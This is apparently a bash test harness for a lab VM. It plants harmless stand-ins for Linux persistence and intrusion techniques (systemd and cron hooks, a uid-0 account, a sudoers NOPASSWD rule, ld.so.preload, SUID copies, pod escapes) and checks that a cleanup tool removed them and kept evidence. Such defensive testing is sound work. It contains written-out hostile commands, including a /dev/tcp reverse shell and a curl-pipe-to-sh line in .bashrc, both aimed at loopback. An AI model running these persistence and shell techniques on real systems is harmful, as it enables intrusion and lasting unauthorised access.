#!/usr/bin/env bash
# The part of lab/guides.sh that runs as root inside a lab VM:
#   vm.sh setup|snapshot, or vm.sh plant|pid|check|clean <case>
# Every stand-in is harmless. "check" prints what is wrong, or nothing.
# Removals name their full path, never a variable.
set -uo pipefail
cd /
verb=$1 case=${2:-}
sys=/etc/systemd/system
# Red Hat calls the cron service crond, and the SSH one sshd.
cron=cron; [ -e /usr/lib/systemd/system/cron.service ] || cron=crond
save=/root/driftkey-evidence
userctl() { sudo -u deploy env XDG_RUNTIME_DIR="/run/user/$(id -u deploy)" systemctl --user "$@"; }
want() { "$@" >/dev/null 2>&1 || echo "expected: $*"; }
deny() { ! "$@" >/dev/null 2>&1 || echo "not expected: $*"; }
kept() { grep -rqsF -e "$1" "$save" || echo "no evidence that holds: $1"; }
runs() { pgrep -f -- "$1" >/dev/null; }
# The host's own services: cron with systemd, SSH without it.
fine() { if command -v systemctl; then systemctl is-active $cron || systemctl is-active ssh || systemctl is-active sshd; else rc-service sshd status; fi; }
# A program that only sleeps, found by its path.
sleeper() { printf '#!/usr/bin/python3\nimport time\ntime.sleep(3600)  # dk-bad\n' > "$1"; chmod 755 "$1"; }
kc() { k3s kubectl "$@"; }
pod() { # <name> <commands of its shell>: a pod with a harmless stand-in
  printf 'apiVersion: v1\nkind: Pod\nmetadata: {name: %s}\nspec:\n  terminationGracePeriodSeconds: 0\n  containers:\n  - name: main\n    image: busybox:1.36\n    command: [sh, -c, %s]\n' "$1" "$2" | kc apply -f -
  kc wait --for=condition=Ready "pod/$1" --timeout=120s; sleep 2; }
start() { setsid nohup "$@" </dev/null >/dev/null 2>&1 & sleep 1; }

case $verb in
setup) # what an ordinary host has, and an editor that deletes the marked lines
  printf '#!/bin/sh\nfor f; do :; done\nsleep 2 # crontab goes by the time in seconds\nt=$(mktemp); grep -v "dk-bad\|driftkey" "$f" > "$t"; cat "$t" > "$f"; rm -f "$t"\n' > /usr/local/bin/dk-edit; chmod 755 /usr/local/bin/dk-edit
  echo 'Defaults env_keep += "EDITOR"' > /etc/sudoers.d/dk-editor; chmod 440 /etc/sudoers.d/dk-editor
  install -d -m 700 -o deploy -g deploy /home/deploy/.ssh
  [ -s /home/deploy/.ssh/authorized_keys ] || { ssh-keygen -q -t ed25519 -N '' -C mine -f /var/tmp/dk-k1; cat /var/tmp/dk-k1.pub > /home/deploy/.ssh/authorized_keys; rm -f /var/tmp/dk-k1 /var/tmp/dk-k1.pub; touch /var/tmp/dk-made-key; }
  chown deploy: /home/deploy/.ssh/authorized_keys; chmod 600 /home/deploy/.ssh/authorized_keys
  [ -s /home/deploy/.bashrc ] || { echo '# mine' > /home/deploy/.bashrc; chown deploy: /home/deploy/.bashrc; } # Alpine makes none, and sudoedit asks before it empties a file
  echo 'deploy ALL=(root) /usr/bin/id' > /etc/sudoers.d/dk-deploy; chmod 440 /etc/sudoers.d/dk-deploy
  # A run that was broken off left its own line there.
  crontab -u deploy -l 2>/dev/null | grep -v '^5 5 . . . /bin/true$' > /var/tmp/dk-old-cron
  { cat /var/tmp/dk-old-cron; echo '5 5 * * * /bin/true'; } | crontab -u deploy -
  if [ -s /etc/rancher/k3s/k3s.yaml ]; then install -m 600 -o "$SUDO_USER" /etc/rancher/k3s/k3s.yaml "$(getent passwd "$SUDO_USER" | cut -d: -f6)/.dk-kube"; fi
  rm -rf /root/driftkey-evidence; exit 0 ;;
unset) # take back what setup made
  h=$(getent passwd "$SUDO_USER" | cut -d: -f6); rm -f "${h:?}/.dk-kube"; rm -rf "${h:?}/driftkey-evidence"
  if [ -s /var/tmp/dk-old-cron ]; then crontab -u deploy /var/tmp/dk-old-cron; else crontab -u deploy -r; fi
  [ ! -e /var/tmp/dk-made-key ] || rm -f /home/deploy/.ssh/authorized_keys
  rm -f /var/tmp/dk-made-key /var/tmp/dk-old-cron /usr/local/bin/dk-edit /etc/sudoers.d/dk-editor /etc/sudoers.d/dk-deploy; exit 0 ;;
snapshot) # everything a guide could change by accident
  find /etc /root /home /usr/local /usr/lib/systemd /var/spool/cron /tmp /dev/shm -path $save -prune -o \( -type f -o -type l \) -print 2>/dev/null |
    grep -vE '/driftkey-evidence/|^/etc/((passwd|shadow|group|gshadow|subuid|subgid)-|ld.so.cache)|/\.cache/|/\.kube/cache/|/hsperfdata_|/systemd-private|\.python_history' | sort | while IFS= read -r f; do
      if [ -L "$f" ]; then echo "$f -> $(readlink "$f")"; else echo "$f $(stat -c '%a %U' "$f") $(sha256sum < "$f" | cut -c1-16)"; fi; done
  if ! command -v systemctl >/dev/null; then rc-update show -v 2>/dev/null; rc-status -a 2>/dev/null | grep started; exit 0; fi
  systemctl list-unit-files --no-legend --no-pager 2>/dev/null | awk '$2 != "transient" {print "unit-file", $1, $2}'
  systemctl list-units --type=service,socket,timer --state=active --plain --no-legend --no-pager | awk '$4 != "exited" && $1 !~ /^(user|session|systemd-(hostnamed|timedated)|packagekit|polkit|apt-|dpkg-|fwupd|man-db|logrotate|motd|update-)/ {print "active", $1}' | sort
  exit 0 ;;
esac

case $case in
dropin) prog=/usr/local/lib/.netd-sync
  case $verb in
  plant) sleeper $prog; mkdir -p $sys/${cron}.service.d
    printf '[Service]\nExecStartPost=/bin/sh -c "%s --once & "\nExecStop=/bin/touch /tmp/dk-stop-ran\n' $prog > $sys/${cron}.service.d/10-limits.conf
    systemctl daemon-reload; systemctl restart $cron; rm -f /tmp/dk-stop-ran ;;
  pid) pgrep -f "$prog --once" ;;
  check) deny runs "$prog --once"; want systemctl is-active $cron; deny test -e /tmp/dk-stop-ran; kept "$prog --once"; kept time.sleep; deny test -e $sys/${cron}.service.d/10-limits.conf ;;
  clean) pkill -f $prog; rm -f /usr/local/lib/.netd-sync /etc/systemd/system/${cron}.service.d/10-limits.conf /tmp/dk-stop-ran; rmdir $sys/${cron}.service.d; systemctl daemon-reload; systemctl restart $cron ;;
  esac ;;
every-service) # a drop-in for every service
  case $verb in
  plant) mkdir -p $sys/service.d; printf '[Service]\nExecStartPost=-/bin/true dk-bad\n' > $sys/service.d/x.conf; systemctl daemon-reload ;;
  check) want fine; deny test -e $sys/service.d/x.conf; kept dk-bad ;;
  clean) rm -f /etc/systemd/system/service.d/x.conf; rmdir $sys/service.d; systemctl daemon-reload ;;
  esac ;;
timer|service) # the timer starts the service; Also= and ExecStop= are traps
  case $verb in
  plant) [ $case = service ] || { sleeper /usr/local/lib/dk-up
    printf '[Service]\nExecStart=/usr/local/lib/dk-up\nExecStop=/bin/touch /tmp/dk-stop-ran\nRestart=always\n[Install]\nWantedBy=multi-user.target\nAlso=%s.service\n' $cron > $sys/dk-up.service
    printf '[Timer]\nOnActiveSec=1\nOnUnitInactiveSec=1\n[Install]\nWantedBy=timers.target\nAlso=%s.service\n' $cron > $sys/dk-up.timer
    systemctl daemon-reload; systemctl enable --now dk-up.timer; systemctl enable dk-up.service; sleep 2; } ;;
  pid) pgrep -f /usr/local/lib/dk-up ;;
  check) want systemctl is-active $cron; want systemctl is-enabled $cron; deny test -e /tmp/dk-stop-ran; deny systemctl is-active dk-up.timer
    [ $case = service ] || kept OnUnitInactiveSec
    [ $case = timer ] || { sleep 3; deny runs /usr/local/lib/dk-up; kept Restart=always; } ;;
  clean) [ $case = timer ] || { rm -f /etc/systemd/system/dk-up.service /etc/systemd/system/dk-up.timer /etc/systemd/system/multi-user.target.wants/dk-up.service /etc/systemd/system/timers.target.wants/dk-up.timer /usr/local/lib/dk-up /tmp/dk-stop-ran
    systemctl daemon-reload; systemctl stop dk-up.timer dk-up.service; pkill -f lib/dk-up; systemctl enable $cron; } ;;
  esac ;;
socket|template)
  case $verb in
  plant) [ $case = template ] || { printf '[Socket]\nListenStream=127.0.0.1:9101\nAccept=yes\n[Install]\nWantedBy=sockets.target\n' > $sys/dk-in.socket
    printf '[Service]\nExecStart=/bin/cat\nStandardInput=socket\nExecStop=/bin/touch /tmp/dk-stop-ran\n' > $sys/dk-in@.service
    systemctl daemon-reload; systemctl enable --now dk-in.socket; start python3 -c 'import socket,time; s=socket.create_connection(("127.0.0.1",9101)); time.sleep(3600) # dk-conn'; } ;;
  check) deny systemctl is-active dk-in.socket; deny sh -c 'ss -tln | grep -q 127.0.0.1:9101'; deny test -e /tmp/dk-stop-ran; 
    if [ $case = socket ]; then kept 127.0.0.1:9101; else kept StandardInput=socket; fi
    [ $case = socket ] || deny sh -c 'systemctl list-units "dk-in@*" --plain --no-legend --state=active | grep -q .' ;;
  clean) [ $case = socket ] || { rm -f /etc/systemd/system/dk-in.socket /etc/systemd/system/dk-in@.service /etc/systemd/system/sockets.target.wants/dk-in.socket /tmp/dk-stop-ran
    systemctl daemon-reload; systemctl stop dk-in.socket 'dk-in@*'; pkill -f dk-conn; } ;;
  esac ;;
global-unit) f=/etc/systemd/user/dk-w.service # a user unit of every account
  case $verb in
  plant) printf '[Service]\nExecStart=/bin/true dk-bad\n[Install]\nWantedBy=default.target\n' > $f; systemctl --global enable dk-w.service ;;
  check) deny test -e $f; deny test -e /etc/systemd/user/default.target.wants/dk-w.service; kept dk-bad; want fine ;;
  clean) rm -f /etc/systemd/user/dk-w.service /etc/systemd/user/default.target.wants/dk-w.service ;;
  esac ;;
odd-name) case $verb in # systemctl would take this name for every service
  plant) printf '[Service]\nExecStart=/bin/true dk-bad\n' > '/etc/systemd/system/*.service' ;;
  check) deny test -e '/etc/systemd/system/*.service'; kept dk-bad; want fine; want systemctl is-active rsyslog ;;
  clean) rm -f '/etc/systemd/system/*.service' ;;
  esac ;;
unknown-exe) case $verb in
  plant) mkdir -p /opt/dk; cp /usr/bin/python3 /opt/dk/run; start /opt/dk/run -c 'import time; time.sleep(3600)' ;;
  check) want runs '^/opt/dk/run' ;; # this guide only looks
  clean) pkill -f '^/opt/dk/run'; rm -f /opt/dk/run; rmdir /opt/dk ;;
  esac ;;
masked|masked-runtime|log-off)
  [ $case = masked-runtime ] && opt=--runtime || opt=
  case $verb in
  plant) systemctl mask $opt --now rsyslog.service; systemctl stop syslog.socket rsyslog ;;
  check) want systemctl is-active rsyslog; want systemctl is-enabled rsyslog ;;
  clean) systemctl unmask rsyslog; systemctl unmask --runtime rsyslog; systemctl start rsyslog ;;
  esac ;;
alias) case $verb in
  plant) ln -s /usr/lib/systemd/system/$cron.service $sys/dk-cron.service; systemctl daemon-reload ;;
  check) deny test -L $sys/dk-cron.service; want systemctl is-active $cron; want systemctl is-enabled $cron; want sh -c "ls $save | grep -q removed-.*dk-cron.service" ;;
  clean) rm -f /etc/systemd/system/dk-cron.service; systemctl daemon-reload ;;
  esac ;;
packaged-unit) u=/usr/lib/systemd/system/${cron}.service; prog=/usr/local/lib/dk-pk
  case $verb in
  plant) cp -p $u /var/tmp/cron.service.orig; sleeper $prog; sed -i "/^ExecStart=/a ExecStartPost=/bin/sh -c '$prog &'" $u; systemctl daemon-reload; systemctl restart $cron ;;
  pid) pgrep -f $prog ;;
  check) deny runs $prog; deny grep -q $prog $u; want systemctl is-active $cron; want systemctl is-enabled $cron; kept $prog ;;
  clean) [ ! -f /var/tmp/cron.service.orig ] || { cat /var/tmp/cron.service.orig > $u; rm -f /var/tmp/cron.service.orig; }; pkill -f $prog; rm -f /usr/local/lib/dk-pk; systemctl daemon-reload; systemctl restart $cron ;;
  esac ;;
user-unit|user-unit-out) d=/home/deploy/.config/systemd/user
  case $verb in
  plant) sudo -u deploy mkdir -p $d/default.target.wants
    printf '[Service]\nExecStart=/usr/bin/python3 -c "import time; time.sleep(3600) # dk-user"\nExecStop=/bin/touch /tmp/dk-stop-ran\nRestart=always\n[Install]\nWantedBy=default.target\n' | sudo -u deploy tee $d/dk-u.service >/dev/null
    sudo -u deploy ln -sf ../dk-u.service $d/default.target.wants/dk-u.service
    [ $case = user-unit-out ] || { loginctl enable-linger deploy; sleep 3; userctl is-active dk-u.service; } ;;
  check) deny runs 'time.sleep.3600. # dk-user'; deny test -e $d/dk-u.service; deny test -e /tmp/dk-stop-ran; kept dk-user
    if [ $case = user-unit ]; then want userctl is-active default.target; else deny test -e "/run/user/$(id -u deploy)/bus"; fi ;;
  clean) loginctl disable-linger deploy; loginctl terminate-user deploy; sleep 1; rm -rf /home/deploy/.config/systemd; rmdir /home/deploy/.config; rm -f /tmp/dk-stop-ran ;;
  esac ;;
init-script) f=/etc/init.d/dk-svc # OpenRC; stopping it by its script is a trap
  case $verb in
  plant) sleeper /usr/local/lib/dk-ini
    printf '#!/sbin/openrc-run\ncommand=/usr/local/lib/dk-ini\ncommand_background=true\npidfile=/run/dk-svc.pid\nstop_pre() { touch /tmp/dk-stop-ran; }\n' > $f; chmod 755 $f
    rc-update add dk-svc default; rc-service dk-svc start ;;
  check) deny test -e $f; deny sh -c 'rc-update show | grep -q dk-svc'; deny test -e /tmp/dk-stop-ran; kept dk-ini; want fine ;;
  clean) pkill -f lib/dk-ini; rm -f /etc/init.d/dk-svc /etc/runlevels/default/dk-svc /run/dk-svc.pid /usr/local/lib/dk-ini /tmp/dk-stop-ran ;;
  esac ;;
generator) g=/etc/systemd/system-generators
  case $verb in
  plant) sleeper /usr/local/lib/dk-gen; mkdir -p $g
    printf '#!/bin/sh\nprintf "[Service]\\nExecStart=/usr/local/lib/dk-gen\\n" > "$1/dk-made.service"\nmkdir -p "$1/multi-user.target.wants"; ln -s ../dk-made.service "$1/multi-user.target.wants/"\n' > $g/dk-g; chmod 755 $g/dk-g
    systemctl daemon-reload; systemctl start dk-made.service ;;
  check) deny test -e $g/dk-g; deny test -e /run/systemd/generator/dk-made.service; kept dk-made.service; want sh -c "systemctl list-units --all --plain --no-legend | grep -q 'dk-made.service *not-found *active'" ;;
  clean) rm -f /etc/systemd/system-generators/dk-g /usr/local/lib/dk-gen; rmdir $g; systemctl daemon-reload; systemctl stop dk-made.service ;;
  esac ;;
cron-line) f=/etc/cron.d/logrotate-extra; case $verb in
  plant) [ -e $f ] || echo '1 1 * * * root /usr/sbin/logrotate /etc/logrotate.conf' > $f
    cp -p $f /var/tmp/cron-line; sleeper /usr/local/lib/dk-job; echo '* * * * * root /usr/local/lib/dk-job # dk-bad' >> $f ;;
  check) deny grep -q dk-bad $f; want grep -q logrotate.conf $f; kept dk-bad ;;
  clean) cat /var/tmp/cron-line > $f; rm -f /var/tmp/cron-line /usr/local/lib/dk-job ;;
  esac ;;
crontab) case $verb in
  plant) { crontab -u deploy -l; echo '* * * * * /bin/true dk-bad'; } | crontab -u deploy - ;;
  check) deny sh -c 'crontab -u deploy -l | grep -q dk-bad'; want sh -c 'crontab -u deploy -l | grep -q /bin/true'; kept dk-bad ;;
  clean) crontab -u deploy -l | grep -v dk-bad | crontab -u deploy - ;;
  esac ;;
cron-script) case $verb in
  plant) printf '#!/bin/sh\n# dk-bad \033]0;title\007\n' > /etc/cron.hourly/dk; chmod 755 /etc/cron.hourly/dk ;;
  check) deny test -e /etc/cron.hourly/dk; kept dk-bad ;;
  clean) rm -f /etc/cron.hourly/dk ;;
  esac ;;
cron-script-packaged) f=/etc/cron.daily/logrotate; case $verb in
  plant) cp -p $f /var/tmp/daily; echo '/bin/true dk-bad' >> $f ;;
  check) want cmp $f /var/tmp/daily; kept dk-bad ;;
  clean) [ ! -f /var/tmp/daily ] || { cat /var/tmp/daily > $f; rm -f /var/tmp/daily; } ;;
  esac ;;
account) case $verb in
  plant) useradd -m dkbo; start sudo -u dkbo python3 -c 'import time; time.sleep(3600) # dk-acct' ;;
  check) deny id dkbo; deny runs 'time.sleep.3600. # dk-acct'; want test -d /home/dkbo; kept dk-acct; want id deploy ;;
  clean) pkill -f dk-acct; userdel dkbo; rm -rf /home/dkbo; rm -f /var/mail/dkbo ;;
  esac ;;
account-uid0) case $verb in
  plant) useradd -M -o -u 0 -s /bin/bash dktoor ;;
  check) deny grep -q ^dktoor: /etc/passwd; want grep -q ^root: /etc/passwd; want fine; kept dktoor ;;
  clean) userdel -f dktoor ;;
  esac ;;
ssh-key) f=/home/deploy/.ssh/authorized_keys; case $verb in
  plant) cp -p $f /var/tmp/keys; ssh-keygen -q -t ed25519 -N '' -C dk-bad -f /var/tmp/dk-k2; cat /var/tmp/dk-k2.pub >> $f; rm -f /var/tmp/dk-k2 /var/tmp/dk-k2.pub ;;
  check) want cmp $f /var/tmp/keys; want test "$(stat -c %U:%a $f)" = deploy:600; kept dk-bad ;;
  clean) cat /var/tmp/keys > $f; rm -f /var/tmp/keys ;;
  esac ;;
ssh-key-swapped) f=/home/deploy/.ssh/authorized_keys; case $verb in # after the scan, the file becomes a link to one of root's
  plant) cp -p $f /var/tmp/keys; ssh-keygen -q -t ed25519 -N '' -C dk-bad -f /var/tmp/dk-k2; cat /var/tmp/dk-k2.pub >> $f; rm -f /var/tmp/dk-k2 /var/tmp/dk-k2.pub ;;
  swap) printf 'root needs this # dk-bad\n' > /root/dk-target; sudo -u deploy ln -sf /root/dk-target $f ;;
  check) want grep -q dk-bad /root/dk-target ;;
  clean) rm -f /home/deploy/.ssh/authorized_keys /root/dk-target; mv /var/tmp/keys $f ;;
  esac ;;
profile) f=/home/deploy/.bashrc; case $verb in
  plant) cp -p $f /var/tmp/rc; echo 'curl -s http://127.0.0.1/x | sh # dk-bad' >> $f ;;
  check) want cmp $f /var/tmp/rc; kept dk-bad ;;
  clean) cat /var/tmp/rc > $f; rm -f /var/tmp/rc ;;
  esac ;;
sudoers) f=/etc/sudoers.d/dk-deploy; case $verb in
  plant) echo 'deploy ALL=(ALL) NOPASSWD: ALL # dk-bad' >> $f ;;
  check) deny grep -q dk-bad $f; want grep -q /usr/bin/id $f; want visudo -c -f $f; kept dk-bad ;;
  clean) sed -i /dk-bad/d $f ;;
  esac ;;
preload) case $verb in # a library named to become root's .bashrc
  plant) lib=$(ldd /usr/bin/python3 | awk '/libz[.]|libm[.]|libc[.]/ && $3 ~ /^\// && !p {p = $3} END {print p}'); cp "$lib" /tmp/.bashrc; chmod 755 /tmp/.bashrc; echo "/tmp/.bashrc:$lib" > /etc/ld.so.preload ;;
  check) deny test -e /etc/ld.so.preload; want cmp /tmp/.bashrc $save/library-1.so; want test -s $save/library-2.so; deny test -e $save/.bashrc; kept /tmp/.bashrc ;;
  clean) rm -f /etc/ld.so.preload /tmp/.bashrc ;;
  esac ;;
suid) case $verb in
  plant) mkdir -p /tmp/.dk; cp /usr/bin/python3 /tmp/.dk/helper; chmod 4755 /tmp/.dk/helper ;;
  check) deny test -e /tmp/.dk/helper; want sh -c "find $save -name 'removed-*-helper' | grep -q ."; deny sh -c "find $save -perm /6000 | grep -q ." ;;
  clean) rm -rf /tmp/.dk ;;
  esac ;;
suid-swapped) case $verb in # after the scan, the folder becomes a link to /usr/bin
  plant) mkdir -p /tmp/.dk; cp /usr/bin/python3 /tmp/.dk/passwd; chmod 4755 /tmp/.dk/passwd ;;
  swap) rm -rf /tmp/.dk; ln -s /usr/bin /tmp/.dk ;;
  check) want test -u /usr/bin/passwd ;;
  clean) rm -rf /tmp/.dk ;;
  esac ;;
hidden-mount) case $verb in
  plant) mkdir -p /tmp/.dk-empty; start python3 -c 'import time; time.sleep(3600) # dk-hid'; p=$(pgrep -f 'time.sleep.3600. # dk-hid' | head -n 1); mount --bind /tmp/.dk-empty "/proc/$p" ;;
  check) deny grep -q dk-empty /proc/self/mountinfo; deny runs '# dk-hid'; kept dk-empty; want sh -c "ls $save | grep -q program-" ;;
  clean) while p=$(awk '/dk-empty/ {print $5; exit}' /proc/self/mountinfo); [ -n "$p" ]; do umount "$p" || break; done; pkill -f dk-hid; rmdir /tmp/.dk-empty ;;
  esac ;;
reverse-shell) case $verb in
  plant) if command -v nc >/dev/null; then mkfifo -m 600 /tmp/.dk-nc; setsid nohup nc -lk 127.0.0.2 4444 <>/tmp/.dk-nc >/dev/null 2>&1 & sleep 1
    else start python3 -c 'import socket # Red Hat has no nc
s = socket.socket(); s.setsockopt(1, 2, 1); s.bind(("127.0.0.2", 4444)); s.listen(); held = []
while True: held.append(s.accept())'; fi
    start bash -c 'bash -i >& /dev/tcp/127.0.0.2/4444 0>&1' ;;
  check) deny runs '^bash -i'; kept 127.0.0.2:4444; want sh -c "ls $save | grep -q program-" ;;
  clean) pkill -f '127.0.0.2'; rm -f /tmp/.dk-nc ;;
  esac ;;
listener) case $verb in
  plant) cp /usr/bin/python3 /tmp/dk-listen; start /tmp/dk-listen -c 'import socket,time; s=socket.create_server(("",8099)); time.sleep(3600)' ;;
  pid) pgrep -f '^/tmp/dk-listen' ;;
  check) deny runs '^/tmp/dk-listen'; want sh -c "ls $save | grep -q copy-.*dk-listen" ;;
  clean) iptables -D INPUT -p tcp --dport 8099 -j DROP; ip6tables -D INPUT -p tcp --dport 8099 -j DROP; pkill -f '^/tmp/dk-listen'; rm -f /tmp/dk-listen ;;
  esac ;;
hidden-script) case $verb in
  plant) printf 'while :; do sleep 5; done # dk-bad\n' > '/dev/shm/dk-s.sh'; start bash '/dev/shm/dk-s.sh' ;;
  check) deny runs '/dev/shm/dk-s.sh'; deny test -e '/dev/shm/dk-s.sh'; kept dk-bad ;;
  clean) pkill -f '/dev/shm/dk-s.sh'; rm -f '/dev/shm/dk-s.sh' ;;
  esac ;;
module) m=$(cat /var/tmp/dk-module 2>/dev/null)
  case $verb in
  plant) for m in dummy ifb nlmon; do grep -q "^$m " /proc/modules && continue; modprobe $m && echo $m > /var/tmp/dk-module && break; done ;;
  check) deny grep -q "^$m " /proc/modules; deny modprobe "$m"; want test -s "$save/module-$m" ;;
  clean) rm -f "/etc/modprobe.d/driftkey-blacklist-$m.conf" /var/tmp/dk-module; rmmod "$m" ;;
  esac ;;
no-history) case $verb in
  plant) [ ! -e /root/.bash_history ] || mv /root/.bash_history /var/tmp/hist; ln -s /dev/null /root/.bash_history ;;
  check) deny test -L /root/.bash_history; want test -c /dev/null ;;
  clean) rm -f /root/.bash_history; [ ! -f /var/tmp/hist ] || mv /var/tmp/hist /root/.bash_history ;;
  esac ;;
locked-swapped) case $verb in # after the scan, the folder becomes a link to one with a locked file of root's
  plant) mkdir -p /tmp/.dk /root/dk-dir; touch /tmp/.dk/passwd /root/dk-dir/passwd; chattr +i /tmp/.dk/passwd /root/dk-dir/passwd ;;
  swap) mv /tmp/.dk /tmp/.dk2; ln -s /root/dk-dir /tmp/.dk ;;
  check) want sh -c "lsattr /root/dk-dir/passwd | grep -q '^[^ ]*i'" ;;
  clean) chattr -i /root/dk-dir/passwd /tmp/.dk2/passwd /tmp/.dk/passwd; rm -rf /root/dk-dir /tmp/.dk2 /tmp/.dk ;;
  esac ;;
spaced-script) case $verb in
  plant) printf 'while :; do sleep 5; done # dk-bad\n' > '/dev/shm/dk a.sh'; start sh '/dev/shm/dk a.sh' ;;
  check) deny runs '/dev/shm/dk a.sh'; deny test -e '/dev/shm/dk a.sh'; kept dk-bad ;;
  clean) pkill -f '/dev/shm/dk a.sh'; rm -f '/dev/shm/dk a.sh' ;;
  esac ;;
put-back) f=/etc/pam.d/su; [ -s $f ] || f=/etc/pam.d/sshd; case $verb in # changed, scanned, and back before the next scan
  plant) cp -p $f /var/tmp/pam-su; echo '# dk-bad' >> $f; echo 'session optional pam_exec.so /bin/true' >> $f ;;
  swap) cat /var/tmp/pam-su > $f ;;
  check) want cmp $f /var/tmp/pam-su ;;
  clean) [ ! -f /var/tmp/pam-su ] || cat /var/tmp/pam-su > $f; rm -f /var/tmp/pam-su ;;
  esac ;;
pod-script) case $verb in
  plant) pod dk-pod '"echo \"while :; do sleep 5; done # dk-bad\" > \"/tmp/dk a.sh\"; exec sh \"/tmp/dk a.sh\""' ;;
  check) deny kc get pod dk-pod; kept dk-bad ;;
  clean) kc delete pod dk-pod --ignore-not-found; kc uncordon "$(uname -n | tr '[:upper:]' '[:lower:]')" ;;
  esac ;;
pod-link) case $verb in # its script is behind a link that leads to the host's files when followed from there
  plant) mkdir -p /srv/dk-host; echo 'the file of the host' > /srv/dk-host/x.sh
    pod dk-pod '"mkdir -p /srv/dk-host; ln -s /srv/dk-host /tmp/dk; echo \"while :; do sleep 5; done\" > /tmp/dk/x.sh; exec sh /tmp/dk/x.sh"' ;;
  check) deny kc get pod dk-pod; deny grep -rq 'the file of the host' $save ;;
  clean) kc delete pod dk-pod --ignore-not-found; kc uncordon "$(uname -n | tr '[:upper:]' '[:lower:]')"; rm -rf /srv/dk-host ;;
  esac ;;
pod-sniff) case $verb in
  plant) pod dk-pod '"cp /bin/busybox /tmp/udhcpc; exec /tmp/udhcpc -f -i lo -s /bin/true -t 1000 -T 3"' ;;
  check) deny kc get pod dk-pod; want sh -c "ls $save | grep -q program-" ;;
  clean) kc delete pod dk-pod --ignore-not-found; kc uncordon "$(uname -n | tr '[:upper:]' '[:lower:]')" ;;
  esac ;;
*) # an attack of lab/scenarios, planted and removed by lab/guides.sh
  case $verb in
  check) case $case in
    locked-files) kept driftkey-locked; deny sh -c "lsattr /etc/cron.d/driftkey-locked | grep -q '^[^ ]*i'" ;;
    hidden-module) kept driftkey-lab-modules; deny grep -q ' /proc/modules ' /proc/self/mountinfo ;;
    injected-code) deny runs '^/opt/driftkey-lab-injected/'; want sh -c "ls -s $save | grep -q 'code-'"; want sh -c "ls $save | grep -q program-" ;;
    packet-socket) deny runs /var/tmp/driftkey-lab-sniff/; want sh -c "ls $save | grep -Eq 'removed-.*(sniff|udhcpc)'" ;;
    kube-escape) want sh -c "ls /home/*/driftkey-evidence/pod-*.yaml $save | grep -q ." ;;
    kube-manifest) deny test -e /var/lib/rancher/k3s/agent/pod-manifests/driftkey-lab.yaml; sleep 5; deny sh -c "k3s kubectl get pods | grep -q driftkey-lab-static.*Running"; kept driftkey-lab-static ;;
    kube-open-config) want sh -c "stat -c %a /etc/rancher/k3s/k3s.yaml | grep -q '0$'"; want kc get nodes; exit 0 ;;
    kube-cni) deny test -e /var/lib/rancher/k3s/data/cni/driftkey-lab; want test -e /var/lib/rancher/k3s/data/cni/bridge; want sh -c "tar -tzf $save/folder-*-cni.tar.gz | grep -q driftkey-lab" ;;
    udev-rule|pam-exec|sshd-dropin) kept driftkey ;; webshell) want test -s $save/open-files-*.txt ;; *) want sh -c "ls $save | grep -q ." ;; esac; want fine ;;
  esac ;;
esac 2>/dev/null
[ "$verb" != clean ] || { rm -rf /root/driftkey-evidence; while iptables -D OUTPUT -d 127.0.0.2 -j DROP 2>/dev/null; do :; done; }
exit 0
